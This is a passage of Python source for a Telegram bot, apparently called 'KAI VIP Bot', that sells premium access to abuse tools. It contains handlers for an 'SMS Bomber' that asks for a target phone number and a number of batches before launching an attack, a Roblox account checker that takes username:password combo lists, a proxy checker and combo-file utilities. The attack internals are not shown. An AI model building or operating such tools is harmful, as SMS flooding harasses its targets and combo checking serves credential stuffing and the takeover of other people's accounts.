                document=InputFile(f, filename=zip_filename),
                caption=f"📁 Split files from `{original_filename}`\n• {len(parts)} parts • {lines_per_file:,} lines each",
                parse_mode="Markdown"
            )
        
        asyncio.create_task(delete_generated_file(zip_filepath))
        
    except Exception as e:
        await progress_msg.edit_text(f"❌ Error creating zip: `{str(e)}`", parse_mode="Markdown")
    
    context.user_data.pop('split_content', None)
    context.user_data.pop('split_filename', None)
    context.user_data.pop('split_total_lines', None)
    await start(update, context)

# ==================== PROXY CHECKER HANDLERS ====================
async def start_proxy_checker(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await update.callback_query.answer("🛠️ Bot under maintenance!", show_alert=True)
            await current_message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        else:
            await current_message.reply_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return

    if not has_access(user_id):
        if update.callback_query:
            await update.callback_query.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the Proxy Checker.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the Proxy Checker.",
                parse_mode="Markdown"
            )
        return

    if user_id in ACTIVE_CHECKERS:
        await current_message.reply_text(
            "⏳ You have an active checker running!\n"
            "Please wait for it to finish.",
            parse_mode="Markdown"
        )
        return

    AWAITING_PROXY_FILE.add(user_id)
    message_text = (
        "🛡️ *Proxy Checker* 🛡️\n\n"
        "Check which proxies are working.\n\n"
        f"📊 *Max proxies:* {CHECKER_LIMIT}\n"
        "⚡ *Processing runs in background*\n\n"
        "📋 *Step 1:*\n"
        "Please upload your proxy list `.txt` file.\n\n"
        "📝 *Format:* One proxy per line\n"
        "• `http://192.168.1.1:8080`\n"
        "• `socks5://192.168.1.1:1080`\n"
        "• `192.168.1.1:8080`\n\n"
        "Send the file now:"
    )
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_proxy_file(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_PROXY_FILE:
        return

    document = update.message.document
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Please upload a `.txt` file!", parse_mode="Markdown")
        return

    try:
        file = await document.get_file()
        content = await file.download_as_bytearray()
        lines = [line.strip() for line in content.decode('utf-8').split('\n') if line.strip()]
        
        if not lines:
            await update.message.reply_text("❌ File is empty!", parse_mode="Markdown")
            return
        
        # Limit to CHECKER_LIMIT
        if len(lines) > CHECKER_LIMIT:
            lines = lines[:CHECKER_LIMIT]
            await update.message.reply_text(f"⚠️ Limited to first {CHECKER_LIMIT} proxies")
        
        context.user_data['proxy_list'] = lines
        AWAITING_PROXY_FILE.discard(user_id)
        AWAITING_PROXY_TIMEOUT.add(user_id)
        
        await update.message.reply_text(
            f"✅ File loaded: `{len(lines)}` proxies\n\n"
            f"Now enter the timeout in seconds (default 15):\n"
            f"📝 *Range:* 5-30 seconds\n\n"
            f"Send the timeout:",
            parse_mode="Markdown"
        )
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")
        AWAITING_PROXY_FILE.discard(user_id)

async def handle_proxy_timeout(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_PROXY_TIMEOUT:
        return

    try:
        timeout = int(update.message.text.strip())
        if timeout < 5 or timeout > 30:
            await update.message.reply_text("❌ Timeout must be between 5-30 seconds!", parse_mode="Markdown")
            return
    except ValueError:
        await update.message.reply_text("❌ Please enter a valid number!", parse_mode="Markdown")
        return

    context.user_data['proxy_timeout'] = timeout
    AWAITING_PROXY_TIMEOUT.discard(user_id)
    AWAITING_PROXY_THREADS.add(user_id)

    await update.message.reply_text(
        f"✅ Timeout: `{timeout}s`\n\n"
        f"Now enter the number of threads (1-50):\n"
        f"📝 *More threads = faster checking*\n"
        f"💡 *Recommended:* 10-20\n\n"
        f"Send the number:",
        parse_mode="Markdown"
    )

async def handle_proxy_threads(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_PROXY_THREADS:
        return

    try:
        threads = int(update.message.text.strip())
        if threads < 1 or threads > 50:
            await update.message.reply_text("❌ Threads must be between 1-50!", parse_mode="Markdown")
            return
    except ValueError:
        await update.message.reply_text("❌ Please enter a valid number!", parse_mode="Markdown")
        return

    proxy_list = context.user_data.get('proxy_list', [])
    timeout = context.user_data.get('proxy_timeout', 15)
    
    if not proxy_list:
        await update.message.reply_text("❌ Session expired! Please start over.", parse_mode="Markdown")
        AWAITING_PROXY_THREADS.discard(user_id)
        return

    AWAITING_PROXY_THREADS.discard(user_id)
    
    # Start background task
    await update.message.reply_text(
        f"🔄 Starting proxy check for `{len(proxy_list)}` proxies...\n"
        f"⏳ This will run in the background.\n"
        f"📊 You'll be notified when done.",
        parse_mode="Markdown"
    )
    
    asyncio.create_task(run_proxy_checker_async(update, context, proxy_list, timeout, threads))
    
    context.user_data.pop('proxy_list', None)
    context.user_data.pop('proxy_timeout', None)

# ==================== ROBLOX CHECKER HANDLERS ====================
async def start_roblox_checker(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await update.callback_query.answer("🛠️ Bot under maintenance!", show_alert=True)
            await current_message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        else:
            await current_message.reply_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return

    if not has_access(user_id):
        if update.callback_query:
            await update.callback_query.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the Roblox Checker.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the Roblox Checker.",
                parse_mode="Markdown"
            )
        return

    if user_id in ACTIVE_CHECKERS:
        await current_message.reply_text(
            "⏳ You have an active checker running!\n"
            "Please wait for it to finish.",
            parse_mode="Markdown"
        )
        return

    AWAITING_ROBLOX_FILE.add(user_id)
    message_text = (
        "🎮 *Roblox Account Checker* 🎮\n\n"
        "Check Roblox accounts for validity and get detailed info.\n\n"
        f"📊 *Max accounts:* {CHECKER_LIMIT}\n"
        "⚡ *Processing runs in background*\n\n"
        "📋 *Step 1:*\n"
        "Please upload your combo `.txt` file.\n\n"
        "📝 *Format:* `username:password` (one per line)\n\n"
        "Send the file now:"
    )
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_roblox_file(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_ROBLOX_FILE:
        return

    document = update.message.document
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Please upload a `.txt` file!", parse_mode="Markdown")
        return

    try:
        file = await document.get_file()
        content = await file.download_as_bytearray()
        lines = [line.strip() for line in content.decode('utf-8').split('\n') if line.strip() and ':' in line]
        
        if not lines:
            await update.message.reply_text("❌ No valid combos found in file!", parse_mode="Markdown")
            return
        
        # Limit to CHECKER_LIMIT
        if len(lines) > CHECKER_LIMIT:
            lines = lines[:CHECKER_LIMIT]
            await update.message.reply_text(f"⚠️ Limited to first {CHECKER_LIMIT} accounts")
        
        AWAITING_ROBLOX_FILE.discard(user_id)
        
        await update.message.reply_text(
            f"✅ File loaded: `{len(lines)}` accounts\n\n"
            f"🔄 Starting Roblox account check in background...\n"
            f"📊 You'll be notified when done.",
            parse_mode="Markdown"
        )
        
        asyncio.create_task(run_roblox_checker_async(update, context, lines))
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")
        AWAITING_ROBLOX_FILE.discard(user_id)

# ==================== SMS BOMBER HANDLERS ====================
async def start_sms_bomber(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await update.callback_query.answer("🛠️ Bot under maintenance!", show_alert=True)
            await current_message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        else:
            await current_message.reply_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return

    if not has_access(user_id):
        if update.callback_query:
            await update.callback_query.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the SMS Bomber.\n"
                "Contact @Tanongmoto to purchase access.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the SMS Bomber.\n"
                "Contact @Tanongmoto to purchase access.",
                parse_mode="Markdown"
            )
        return

    AWAITING_SMS_NUMBER.add(user_id)
    message_text = (
        "📱 *SMS Bomber* 📱\n\n"
        "⚠️ *WARNING:* Use responsibly!\n\n"
        "Please enter the phone number to bomb:\n"
        "📝 *Format:* `09123456789` or `639123456789`\n\n"
        "Type /cancel to abort."
    )
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_sms_number(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_SMS_NUMBER:
        return

    number = update.message.text.strip()
    
    import re
    phone_pattern = r'^(\+63|0|9)\d{9,10}$'
    if not re.match(phone_pattern, number):
        await update.message.reply_text(
            "❌ Invalid phone number!\n\n"
            "Please use format:\n"
            "• `09123456789`\n"
            "• `639123456789`\n"
            "• `+639123456789`",
            parse_mode="Markdown"
        )
        return
    
    context.user_data['sms_number'] = number
    AWAITING_SMS_NUMBER.discard(user_id)
    AWAITING_SMS_AMOUNT.add(user_id)
    
    await update.message.reply_text(
        f"✅ Target number: `{number}`\n\n"
        f"Now enter the number of batches (1-20):\n"
        f"📝 Each batch sends ~11 SMS messages\n"
        f"💡 *Max recommended:* 10 batches\n\n"
        f"Send the number:",
        parse_mode="Markdown"
    )

async def handle_sms_amount(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_SMS_AMOUNT:
        return

    try:
        amount = int(update.message.text.strip())
        if amount < 1 or amount > 20:
            await update.message.reply_text(
                "❌ Invalid amount!\n\n"
                "Please enter a number between **1** and **20** batches.",
                parse_mode="Markdown"
            )
            return
    except ValueError:
        await update.message.reply_text(
            "❌ Invalid input!\n\n"
            "Please enter a valid number.",
            parse_mode="Markdown"
        )
        return

    number = context.user_data.get('sms_number')
    if not number:
        await update.message.reply_text("❌ Session expired! Please start over.", parse_mode="Markdown")
        AWAITING_SMS_AMOUNT.discard(user_id)
        return

    AWAITING_SMS_AMOUNT.discard(user_id)
    
    bomber = SMSBomber()
    await bomber.execute_attack(number, amount, update, context)
    
    context.user_data.pop('sms_number', None)
    await start(update, context)

# ==================== HANDLE MESSAGE ====================
async def handle_message(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    
    if MAINTENANCE_MODE and not is_at_least_role(user_id, "owner"):
        await update.message.reply_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return

    if user_id in AWAITING_LOOKUP_ROLE:
        await handle_lookup_role(update, context)
    elif user_id in AWAITING_LOOKUP_ZONE:
        await handle_lookup_zone(update, context)
    elif user_id in AWAITING_SEARCH_KEYWORD:
        await handle_search_keyword_input(update, context)
    elif user_id in AWAITING_SEARCH_LINES:
        await handle_search_lines_input(update, context)
    elif user_id in AWAITING_SMS_NUMBER:
        await handle_sms_number(update, context)
    elif user_id in AWAITING_SMS_AMOUNT:
        await handle_sms_amount(update, context)
    elif user_id in AWAITING_FEEDBACK:
        await handle_feedback(update, context)
    elif user_id in AWAITING_KEY_INPUT:
        await handle_enter_key(update, context)
    elif user_id in AWAITING_REVOKE_USER:
        await handle_revoke_user(update, context)
    elif user_id in AWAITING_ANNOUNCEMENT:
        await handle_announcement(update, context)
    elif user_id in AWAITING_KEY_COUNT:
        await handle_key_count(update, context)
    elif user_id in AWAITING_KEY_DURATION:
        await handle_key_duration(update, context)
    elif user_id in AWAITING_DELETE_KEY:
        await handle_delete_key(update, context)
    elif user_id in AWAITING_ROLE_USER_ID:
        await handle_role_user_id_input(update, context)
    elif user_id in AWAITING_PROXY_FILE:
        await handle_proxy_file(update, context)
    elif user_id in AWAITING_PROXY_TIMEOUT:
        await handle_proxy_timeout(update, context)
    elif user_id in AWAITING_PROXY_THREADS:
        await handle_proxy_threads(update, context)
    elif user_id in AWAITING_ROBLOX_FILE:
        await handle_roblox_file(update, context)
    elif user_id in AWAITING_UPLOAD_FILE:
        await handle_upload_file(update, context)
    elif user_id in AWAITING_COMBO_FILE1:
        await handle_combo_file1(update, context)
    elif user_id in AWAITING_COMBO_FILE2:
        await handle_combo_file2(update, context)
    elif user_id in AWAITING_COMBO_OUTPUT:
        await handle_combo_output(update, context)
    elif user_id in AWAITING_URL_FILE:
        await handle_url_file(update, context)
    elif user_id in AWAITING_URL_OUTPUT:
        await handle_url_output(update, context)
    elif user_id in AWAITING_DUPLICATE_FILE:
        await handle_duplicate_file(update, context)
    elif user_id in AWAITING_DUPLICATE_OUTPUT:
        await handle_duplicate_output(update, context)
    elif user_id in AWAITING_TOOL_UPLOAD:
        await handle_tool_upload(update, context)
    elif user_id in AWAITING_TOOL_NAME:
        await handle_tool_name(update, context)
    elif user_id in AWAITING_SPLIT_FILE:
        await handle_split_file(update, context)
    elif user_id in AWAITING_SPLIT_LINES:
        await handle_split_lines(update, context)
    else:
        await start(update, context)

# ==================== LOOKUP HANDLERS ====================
async def cmd_lookup(update: Update, context: CallbackContext) -> None:
    user_id = update.effective_user.id
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        await update.message.reply_text(
            "🛠️ Maintenance Mode Active\n\n"
            "The bot is currently undergoing maintenance. Please try again later!",
            parse_mode="Markdown"
        )
        return

    if not has_access(user_id):
        await update.message.reply_text(
            "🔒 Premium Access Required!\n\n"
            "You need active premium access to use the /lookup command. Please use an access key or contact @Tanongmoto to purchase access.",
            parse_mode="Markdown"
        )
        return

    if len(context.args) == 2:
        role_id = context.args[0]
        zone_id = context.args[1]
        
        if not role_id.isdigit() or not zone_id.isdigit():
            await update.message.reply_text("❌ Both role_id and zone_id must be numbers!", parse_mode="Markdown")
            return
        
        processing_msg = await update.message.reply_text(f"🔍 Looking up player with Role ID: `{role_id}` and Zone ID: `{zone_id}`...", parse_mode="Markdown")
        
        player_data = lookup_player(role_id, zone_id)
        
        if player_data:
            result = format_lookup_result(player_data, role_id, zone_id)
            await processing_msg.edit_text(result, parse_mode="Markdown")
        else:
            await processing_msg.edit_text("❌ Failed to retrieve player information. Please check the IDs and try again.", parse_mode="Markdown")
    else:
        AWAITING_LOOKUP_ROLE.add(user_id)
        await update.message.reply_text(
            "🔍 *Player Lookup* 🔍\n\n"
            "Please send the **Role ID** (numbers only):\n\n"
            "💡 *Example:* `123456789`\n\n"
            "Type /cancel to abort.",
            parse_mode="Markdown"
        )

async def handle_lookup_role(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_LOOKUP_ROLE:
        return
    
    role_id = update.message.text.strip()
    
    if not role_id.isdigit():
        await update.message.reply_text("❌ Role ID must be numbers only! Please try again:", parse_mode="Markdown")
        return
    
    context.user_data['lookup_role_id'] = role_id
    AWAITING_LOOKUP_ROLE.discard(user_id)
    AWAITING_LOOKUP_ZONE.add(user_id)
    
    await update.message.reply_text(
        f"✅ Role ID accepted: `{role_id}`\n\n"
        "Now please send the **Zone ID** (numbers only):\n\n"
        "💡 *Example:* `1234`\n\n"
        "Type /cancel to abort.",
        parse_mode="Markdown"
    )

async def handle_lookup_zone(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_LOOKUP_ZONE:
        return
    
    zone_id = update.message.text.strip()
    
    if not zone_id.isdigit():
        await update.message.reply_text("❌ Zone ID must be numbers only! Please try again:", parse_mode="Markdown")
        return
    
    role_id = context.user_data.get('lookup_role_id')
    
    if not role_id:
        await update.message.reply_text("❌ Session expired. Please use /lookup again.", parse_mode="Markdown")
        AWAITING_LOOKUP_ZONE.discard(user_id)
        return
    
    AWAITING_LOOKUP_ZONE.discard(user_id)
    context.user_data.pop('lookup_role_id', None)
    
    processing_msg = await update.message.reply_text(f"🔍 Looking up player with Role ID: `{role_id}` and Zone ID: `{zone_id}`...", parse_mode="Markdown")
    
    player_data = lookup_player(role_id, zone_id)
    
    if player_data:
        result = format_lookup_result(player_data, role_id, zone_id)
        await processing_msg.edit_text(result, parse_mode="Markdown")
    else:
        await processing_msg.edit_text("❌ Failed to retrieve player information. Please check the IDs and try again.", parse_mode="Markdown")

# ==================== MAIN FUNCTION ====================
def main():
    try:
        load_existing_data()
        load_keyword_stats()
        
        application = Application.builder().token(TOKEN).build()
        
        application.bot_data['available_tools'] = {}
        
        application.add_handler(CommandHandler("lookup", cmd_lookup))
        application.add_handler(CommandHandler("start", verify_and_start))
        application.add_handler(CommandHandler("approve_keys", approve_pending_keys))
        
        enc_handler = ConversationHandler(
            entry_points=[CallbackQueryHandler(start_encryption, pattern="^start_encryption$")],
            states={
                SELECTING_ENC_METHOD: [
                    MessageHandler(filters.TEXT & ~filters.COMMAND, select_enc_method),
                    CallbackQueryHandler(handle_enc_method_callback, pattern=r'^enc_method_\d+$'),
                    CallbackQueryHandler(enc_handle_pagination, pattern=r'^enc_page_\d+$'),
                ],
                SELECTING_ENC_COUNT: [MessageHandler(filters.TEXT & ~filters.COMMAND, select_enc_count)],
                UPLOADING_ENC_FILE: [
                    MessageHandler(filters.Document.ALL, handle_enc_file_upload),
                    MessageHandler(filters.TEXT & ~filters.COMMAND, fallback_encryption_text),
                ],
            },
            fallbacks=[
                CallbackQueryHandler(cancel_encryption_conv, pattern="^cancel_encryption_conv$"),
                MessageHandler(filters.ALL, fallback_encryption_document)
            ]
        )
        application.add_handler(enc_handler)
        
        application.add_handler(CallbackQueryHandler(callback_handler))
        
        application.add_handler(MessageHandler(filters.ALL & filters.ChatType.PRIVATE, handle_message))
        
        async def error_handler(update: object, context: CallbackContext):
            logging.error(f"Error: {context.error}")
        application.add_error_handler(error_handler)
        
        logging.info("🚀 Starting KAI VIP Bot...")
        logging.info(f"👑 Admin ID: {ADMIN_ID}")
        logging.info(f"✅ Auto-Approve Keys: {AUTO_APPROVE_KEYS}")
        logging.info(f"📢 Required Channel: {REQUIRED_CHANNEL}")
        logging.info(f"📊 Checker Limit: {CHECKER_LIMIT}")
        
        application.run_polling(allowed_updates=Update.ALL_TYPES)
        
    except Exception as e:
        logging.error(f"Critical error: {e}")
        raise

if __name__ == "__main__":
    main()